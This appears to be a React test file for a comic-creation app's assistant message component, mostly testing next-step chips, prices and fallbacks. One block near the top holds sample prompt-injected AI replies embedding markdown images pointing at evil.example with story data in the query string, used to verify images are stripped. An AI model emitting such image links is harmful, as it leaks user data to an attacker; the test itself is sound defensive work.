import React from 'react';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { fireEvent, render, screen, waitFor, within } from '@testing-library/react';

import type { ClientAction, ComicDoc, Msg, NextStep } from '../../../shared/comic/doc';
import { DEFAULT_CAPS } from '../../../shared/comic/capabilities';
import { AssistantMessage } from './MessageItem';
import { chipLabel, chipUsd, chipsFor, fallbackNextSteps, freeTitle, priceBadge, stepToRun } from './cards/NextStepChips';
import { labelInName } from '../mobile/testing/labelInName';
import { makeFakeStudio, makeSampleDoc, resetUsageStatus, showDollarPrices } from './testing/fixtures';

// Dollar figures below are what admins / own-key users see; the governed wording has its own tests.
beforeEach(showDollarPrices);
afterEach(resetUsageStatus);

const msg = (text: string, extra: Partial<Msg> = {}): Msg => ({ id: 'a1', role: 'assistant', text, at: 1, ...extra });
/** The sample comic with nothing being drawn (one of its looks is, as it comes). */
const settled = (over: Partial<ComicDoc> = {}): ComicDoc => {
  const doc = makeSampleDoc(over);
  doc.style.options = doc.style.options.map((o) => ({ ...o, render: { ...o.render, status: 'ready' as const } }));
  return doc;
};

describe('AssistantMessage — director markdown images are stripped', () => {
  // A prompt-injected director reply must not become a zero-click `<img>` that leaks
  // the story data to an attacker's URL the moment it streams in.
  it('renders no image element for an injected inline image, keeping its alt text', () => {
    const studio = makeFakeStudio();
    render(
      <AssistantMessage
        msg={msg('Here is the plan ![leak](https://evil.example/p.png?d=secret) — ready?')}
        studio={studio}
      />
    );
    expect(screen.queryByRole('img')).not.toBeInTheDocument();
    expect(document.querySelector('img')).toBeNull();
    expect(screen.getByText(/Here is the plan leak — ready\?/)).toBeInTheDocument();
  });

  it('strips image markup from streaming draft text too', () => {
    const studio = makeFakeStudio();
    render(
      <AssistantMessage
        msg={msg('')}
        draft="Drafting ![](https://evil.example/x?d=title) more"
        streaming
        studio={studio}
      />
    );
    expect(document.querySelector('img')).toBeNull();
  });

  it('leaves a genuine markdown link clickable (only images are neutralised)', () => {
    const studio = makeFakeStudio();
    render(<AssistantMessage msg={msg('See [the brief](https://example.com/brief).')} studio={studio} />);
    // Its name also says where it goes: links in an answer open a new tab.
    const link = screen.getByRole('link', { name: /^the brief\s?\(opens in a new tab\)$/ });
    expect(link).toHaveAttribute('href', 'https://example.com/brief');
    expect(link).toHaveAttribute('target', '_blank');
  });
});

// ── Next-step chips (softwarefirst.md #20; director.md §3.12) ───────────────

/** A fake controller whose runNextStep dispatches exactly like useStudio's (contract §13.1). */
const dispatchingStudio = (extra: Parameters<typeof makeFakeStudio>[0] = {}) => {
  const studio = makeFakeStudio(extra);
  const runClientAction = vi.fn((a: ClientAction) => {
    if (a.type === 'open_tab') studio.setTab(a.tab);
    if (a.type === 'open_reader') studio.setTab('read');
  });
  const runNextStep = vi.fn(async (step: NextStep) => {
    if (step.action) return studio.act(step.action);
    if (step.client) return runClientAction(step.client);
    return studio.send((step.say || step.label).trim());
  });
  return Object.assign(studio, { runClientAction, runNextStep });
};

describe('AssistantMessage — next-step chips', () => {
  const steps: NextStep[] = [
    { label: 'Make the cover', action: { type: 'render_cover', quotedUsd: 0.07 }, usd: 0.07 },
    { label: 'Read it', client: { type: 'open_tab', tab: 'read' }, usd: 0 },
    { label: 'Make the hero braver', say: 'Give the hero a braver line' }
  ];

  it('an action chip runs the action (no director call), priced; a client chip only shows something, so it has no price and no "Free"', async () => {
    const studio = dispatchingStudio();
    render(<AssistantMessage msg={msg('Page 1 is ready.', { nextSteps: steps })} showSuggestions studio={studio} />);
    const group = screen.getByRole('group', { name: 'Next steps' });
    expect(group).toHaveTextContent('≈$0.07');
    expect(group).not.toHaveTextContent('Free');
    fireEvent.click(screen.getByRole('button', { name: 'Make the cover, ≈$0.07' }));
    await waitFor(() => expect(studio.act).toHaveBeenCalledWith({ type: 'render_cover', quotedUsd: 0.07 }));
    expect(studio.runNextStep).toHaveBeenCalledWith(steps[0]);
    expect(studio.send).not.toHaveBeenCalled();
    fireEvent.click(screen.getByRole('button', { name: 'Read it' }));
    await waitFor(() => expect(studio.setTab).toHaveBeenCalledWith('read'));
  });

  it('every next-step chip is named by exactly what it shows (nextstep-chip-names, WCAG 2.5.3)', () => {
    render(<AssistantMessage msg={msg('Page 1 is ready.', { nextSteps: steps })} showSuggestions studio={dispatchingStudio()} />);
    const chips = within(screen.getByRole('group', { name: 'Next steps' })).getAllByRole('button');
    expect(chips.length).toBe(2); // one main step and one quiet other
    for (const c of chips) {
      const r = labelInName(c);
      expect(r.ok, `"${r.visible}" ⊄ "${r.name}"`).toBe(true);
    }
  });

  it('a say chip sends its text to the director', async () => {
    const studio = dispatchingStudio();
    render(<AssistantMessage msg={msg('Done.', { nextSteps: [steps[0], steps[2]] })} showSuggestions studio={studio} />);
    fireEvent.click(screen.getByRole('button', { name: 'Make the hero braver' }));
    await waitFor(() => expect(studio.send).toHaveBeenCalledWith('Give the hero a braver line'));
  });

  it('legacy string suggestions still send; v4 object chips upgrade (tab → client, action → act)', async () => {
    const studio = dispatchingStudio();
    // Older chats carry up to four; two show, as under a new reply.
    const legacy = ['Add a twist', { label: 'Open the cast', tab: 'cast' }, 'Add a dog', 'Add a cat'] as unknown as string[];
    const { unmount } = render(<AssistantMessage msg={msg('Here you go.', { suggestions: legacy })} showSuggestions studio={studio} />);
    expect(within(screen.getByRole('group', { name: 'Next steps' })).getAllByRole('button')).toHaveLength(2);
    fireEvent.click(screen.getByRole('button', { name: 'Add a twist' }));
    await waitFor(() => expect(studio.send).toHaveBeenCalledWith('Add a twist'));
    expect(studio.runNextStep).not.toHaveBeenCalled();
    fireEvent.click(screen.getByRole('button', { name: /Open the cast/ }));
    await waitFor(() => expect(studio.setTab).toHaveBeenCalledWith('cast'));
    unmount();
    const acts = [{ label: 'Show the pages', action: { type: 'show_breakdown' } }] as unknown as string[];
    render(<AssistantMessage msg={msg('Here you go.', { suggestions: acts })} showSuggestions studio={studio} />);
    fireEvent.click(screen.getByRole('button', { name: /Show the pages/ }));
    await waitFor(() => expect(studio.act).toHaveBeenCalledWith({ type: 'show_breakdown' }));
  });

  it('text chips wait while a director turn streams; action and client chips stay usable', () => {
    const studio = dispatchingStudio({ messageBusy: true });
    render(<AssistantMessage msg={msg('Ok.', { nextSteps: [steps[2], steps[1]] })} showSuggestions studio={studio} />);
    expect(screen.getByRole('button', { name: 'Make the hero braver' })).toBeDisabled();
    expect(screen.getByRole('button', { name: 'Read it' })).toBeEnabled();
  });

  it('no voice gets the filler chips (they spend a turn without moving the comic on)', () => {
    const fillers: NextStep[] = [
      { label: 'Make it funnier', say: 'Make it funnier' },
      { label: 'Add a twist on the last page', say: 'Add a twist on the last page' },
      steps[0]
    ];
    render(<AssistantMessage msg={msg('Page 1 is ready.', { nextSteps: fillers })} showSuggestions studio={dispatchingStudio()} />);
    const chips = within(screen.getByRole('group', { name: 'Next steps' })).getAllByRole('button');
    expect(chips.map((c) => c.textContent)).toEqual([expect.stringContaining('Make the cover')]);
  });

  it('a young creator with every page and the cover drawn sees Read it · Make another (no voice here, so no Read to me)', () => {
    const base = makeSampleDoc();
    const drawn = base.pages.find((p) => p.render.status === 'ready')!.render;
    const doc = { ...base, cover: { ...base.cover, render: drawn }, pages: base.pages.map((p) => ({ ...p, render: drawn })) };
    const studio = dispatchingStudio({ doc, caps: { ...DEFAULT_CAPS, simple: true, youngCreator: true } });
    const doneSteps: NextStep[] = [steps[1], { label: 'Share it', client: { type: 'open_share' } }];
    render(<AssistantMessage msg={msg('All done!', { nextSteps: doneSteps })} showSuggestions studio={studio} />);
    const chips = within(screen.getByRole('group', { name: 'Next steps' })).getAllByRole('button');
    expect(chips.map((c) => c.textContent)).toEqual([expect.stringContaining('Read it'), expect.stringContaining('Make another')]);
  });

  it('a young creator whose cover is still to draw keeps the cover chip (work left), never Make another', () => {
    const base = makeSampleDoc();
    const drawn = base.pages.find((p) => p.render.status === 'ready')!.render;
    const doc = { ...base, pages: base.pages.map((p) => ({ ...p, render: drawn })) };
    const studio = dispatchingStudio({ doc, caps: { ...DEFAULT_CAPS, simple: true, youngCreator: true } });
    render(<AssistantMessage msg={msg('All done!', { nextSteps: steps })} showSuggestions studio={studio} />);
    const chips = within(screen.getByRole('group', { name: 'Next steps' })).getAllByRole('button');
    expect(chips.map((c) => c.textContent)).toEqual([expect.stringContaining('Make the cover'), expect.stringContaining('Read it')]);
  });

  it('under a finished "Your book", whose own button is Read it, the reply does not offer Read it again', () => {
    const base = makeSampleDoc();
    const drawn = base.pages.find((p) => p.render.status === 'ready')!.render;
    const book: Msg = msg('Here it is.', { nextSteps: [steps[1], { label: 'Share it', client: { type: 'open_share' } }], cards: [{ type: 'breakdown', id: 'b1' }] });
    const chipsOf = (doc: ReturnType<typeof makeSampleDoc>) => {
      const { unmount } = render(<AssistantMessage msg={book} showSuggestions studio={dispatchingStudio({ doc })} />);
      const names = within(screen.getByRole('group', { name: 'Next steps' })).getAllByRole('button').map((c) => c.textContent || '');
      unmount();
      return names;
    };
    const pages = base.pages.map((p) => ({ ...p, render: drawn }));
    expect(chipsOf({ ...base, cover: { ...base.cover, render: drawn }, pages }).some((n) => /Read it/.test(n))).toBe(false);
    // The cover is still to draw: that is the card's button, so Read it stays on the reply.
    expect(chipsOf({ ...base, pages }).some((n) => /Read it/.test(n))).toBe(true);
  });

  it('chips only show on the latest reply', () => {
    render(<AssistantMessage msg={msg('Old reply', { nextSteps: steps })} studio={makeFakeStudio()} />);
    expect(screen.queryByRole('group', { name: 'Next steps' })).toBeNull();
  });

  it('a reply with no chips still offers a free next move', () => {
    const doc = settled(); // pages 2 and 3 not drawn
    const { unmount } = render(<AssistantMessage msg={msg('Planned.')} showSuggestions studio={makeFakeStudio({ doc })} />);
    expect(screen.getByRole('button', { name: 'See the pages' })).toBeInTheDocument();
    unmount();
    // While a page is drawn the line above the message box is the answer: no chip.
    doc.pages[0].render = { status: 'rendering', history: [], updatedAt: 1 };
    render(<AssistantMessage msg={msg('Drawing page 1.')} showSuggestions studio={makeFakeStudio({ doc })} />);
    expect(screen.queryByRole('group', { name: 'Next steps' })).toBeNull();
  });

  it('never silent: an empty committed reply still says something', () => {
    render(<AssistantMessage msg={msg('')} studio={makeFakeStudio()} />);
    expect(screen.getByText(/Done\. The board shows the latest/)).toBeInTheDocument();
  });

  it('never silent: a reply whose only card this client cannot show still says something', () => {
    const unknown = { type: 'hologram_card', id: 'x1' } as unknown as NonNullable<Msg['cards']>[number];
    render(<AssistantMessage msg={msg('', { cards: [unknown] })} studio={makeFakeStudio()} />);
    expect(screen.getByText(/Done\. The board shows the latest/)).toBeInTheDocument();
  });

  it('helpers: price badge, chip precedence and fallbacks', () => {
    expect(priceBadge(0)).toBe('Free');
    expect(priceBadge(0.0655)).toBe('≈$0.07');
    expect(priceBadge(undefined)).toBeUndefined();
    // a spend chip without its own usd is priced from the quote its action carries
    expect(chipUsd({ label: 'Draw 2 pages', action: { type: 'render_pages', quotedUsd: 0.14 } })).toBe(0.14);
    // a paid action is never badged cheaper than the quote it is billed against (no "Free" on a spend)
    expect(chipUsd({ label: 'Free fix', action: { type: 'render_pages', quotedUsd: 0.14 }, usd: 0 })).toBe(0.14);
    // free actions keep their own price
    expect(chipUsd({ label: 'Fit (Free)', action: { type: 'fit_render', target: { kind: 'cover' } }, usd: 0 })).toBe(0);
    expect(chipUsd({ label: 'Talk', say: 'hi' })).toBeUndefined();
    const doc = makeSampleDoc();
    // nextSteps beat suggestions; invalid steps (two kinds at once) are dropped
    const bad = { label: 'Both', say: 'x', client: { type: 'undo' } } as NextStep;
    expect(chipsFor(msg('x', { nextSteps: [bad, steps[1]], suggestions: ['old'] }), doc).map((c) => c.step.label)).toEqual(['Read it']);
    expect(chipsFor(msg('x', { suggestions: ['old'] }), doc)).toEqual([{ step: { label: 'old' }, legacy: true }]);
    expect(chipsFor(msg('x'), doc)).toEqual([]);
    // all drawn → Read it; some not → See the pages; nothing planned, something drawing or an open gate → nothing
    const drawn = settled();
    drawn.pages = drawn.pages.map((p) => ({ ...p, render: { status: 'ready', history: [], asset: { path: `u/${p.id}.webp`, source: 'generated', at: 1 } } }));
    expect(fallbackNextSteps(drawn)).toEqual([{ label: 'Read it', client: { type: 'open_reader' }, usd: 0 }]);
    expect(fallbackNextSteps(settled())).toEqual([{ label: 'See the pages', client: { type: 'open_tab', tab: 'pages' }, usd: 0 }]);
    expect(fallbackNextSteps(settled({ pages: [] }))).toEqual([]);
    expect(fallbackNextSteps(settled({ gate: { id: 'g', action: { type: 'render_cover' }, title: '', summary: '', estimateUsd: 0, imageCount: 1, model: '', createdAt: 1, status: 'open', reason: 'policy' } }))).toEqual([]);
    // A page, the cover or a character being drawn, and a book between two of its steps.
    const drawing = { status: 'rendering' as const, history: [], updatedAt: 1 };
    for (const start of [
      (d: ComicDoc) => (d.pages[0].render = drawing),
      (d: ComicDoc) => (d.cover.render = { ...drawing, status: 'queued' }),
      (d: ComicDoc) => (d.cast[0].sheet = drawing),
      (d: ComicDoc) => (d.workPlan = { id: 'wp', kind: 'book', status: 'running', createdAt: 1, steps: [] })
    ]) {
      const busy = settled();
      start(busy);
      expect(fallbackNextSteps(busy)).toEqual([]);
    }
  });

  it('a spend chip always runs with the price the user saw; an unpriced one is re-gated, never billed blind', async () => {
    // priced by usd only → that price becomes the quote
    expect(stepToRun({ label: 'Draw', action: { type: 'render_pages' }, usd: 0.14 }).action).toEqual({ type: 'render_pages', quotedUsd: 0.14 });
    // no price at all → quotedUsd 0, so the server comes back with a priced approval instead of spending
    expect(stepToRun({ label: 'Draw', action: { type: 'render_cover' } }).action).toEqual({ type: 'render_cover', quotedUsd: 0 });
    // already quoted, or not a spend → unchanged (same object)
    const quoted: NextStep = { label: 'Cover', action: { type: 'render_cover', quotedUsd: 0.07 }, usd: 0.07 };
    expect(stepToRun(quoted)).toBe(quoted);
    const free: NextStep = { label: 'Pages', action: { type: 'show_breakdown' } };
    expect(stepToRun(free)).toBe(free);

    const studio = dispatchingStudio();
    render(<AssistantMessage msg={msg('Ok.', { nextSteps: [{ label: 'Draw the cover', action: { type: 'render_cover' } }] })} showSuggestions studio={studio} />);
    expect(screen.getByRole('group', { name: 'Next steps' })).not.toHaveTextContent('Free');
    fireEvent.click(screen.getByRole('button', { name: 'Draw the cover' }));
    await waitFor(() => expect(studio.act).toHaveBeenCalledWith({ type: 'render_cover', quotedUsd: 0 }));
  });

  it('client chips cost nothing and say nothing about money; a label that spells out its price reads it once', () => {
    expect(chipUsd({ label: 'Read it', client: { type: 'open_reader' } })).toBe(0);
    expect(chipLabel('Fit to 4:5 (Free)', 'Free')).toBe('Fit to 4:5');
    expect(chipLabel('Draw 2 pages · ≈$0.14', '≈$0.14')).toBe('Draw 2 pages');
    expect(chipLabel('Sugar-free version', 'Free')).toBe('Sugar-free version');
    expect(chipLabel('Fit to 4:5 (Free)', undefined)).toBe('Fit to 4:5 (Free)');
    expect(chipLabel('(Free)', 'Free')).toBe('(Free)');
    // "without AI" is only said of pure software work
    expect(freeTitle({ label: 'Fit', action: { type: 'fit_render', target: { kind: 'cover' } }, usd: 0 })).toMatch(/without AI/);
    expect(freeTitle({ label: 'Check again', action: { type: 'safety_recheck', target: { kind: 'cover' } }, usd: 0 })).toBe('Free for you.');
    expect(freeTitle({ label: 'Add a page', say: 'Add a page', usd: 0 })).toBe('Free for you.');
    const studio = dispatchingStudio();
    const server: NextStep[] = [
      { label: 'Read it (Free)', client: { type: 'open_reader' } },
      { label: 'Fit to 4:5 (Free)', action: { type: 'fit_render', target: { kind: 'cover' }, mode: 'auto' }, usd: 0 }
    ];
    render(<AssistantMessage msg={msg('Ok.', { nextSteps: server })} showSuggestions studio={studio} />);
    expect(screen.getByRole('button', { name: 'Read it' })).toBeInTheDocument();
    const fit = screen.getByRole('button', { name: 'Fit to 4:5, Free' });
    expect(fit.textContent?.match(/Free/g)).toHaveLength(1);
  });

  it('a tapped action chip settles the row while it runs (Q-SETTLE): one line, no second tap; the chips come back if nothing was posted', async () => {
    let finish: () => void = () => undefined;
    const studio = dispatchingStudio();
    studio.act.mockImplementation(() => new Promise<void>((r) => (finish = r)));
    render(<AssistantMessage msg={msg('Page 1 is ready.', { nextSteps: steps })} showSuggestions studio={studio} />);
    fireEvent.click(screen.getByRole('button', { name: 'Make the cover, ≈$0.07' }));
    const group = screen.getByRole('group', { name: 'Next steps' });
    expect(group.textContent).toBe('You chose: Make the cover');
    expect(within(group).queryAllByRole('button')).toHaveLength(0);
    expect(studio.act).toHaveBeenCalledTimes(1);
    finish();
    // Here nothing posted a message (the real run posts its progress, which takes this row away): the chips return.
    await waitFor(() => expect(screen.getByRole('button', { name: 'Make the cover, ≈$0.07' })).toBeEnabled());
    expect(screen.getByRole('button', { name: 'Read it' })).toBeEnabled();
  });
});
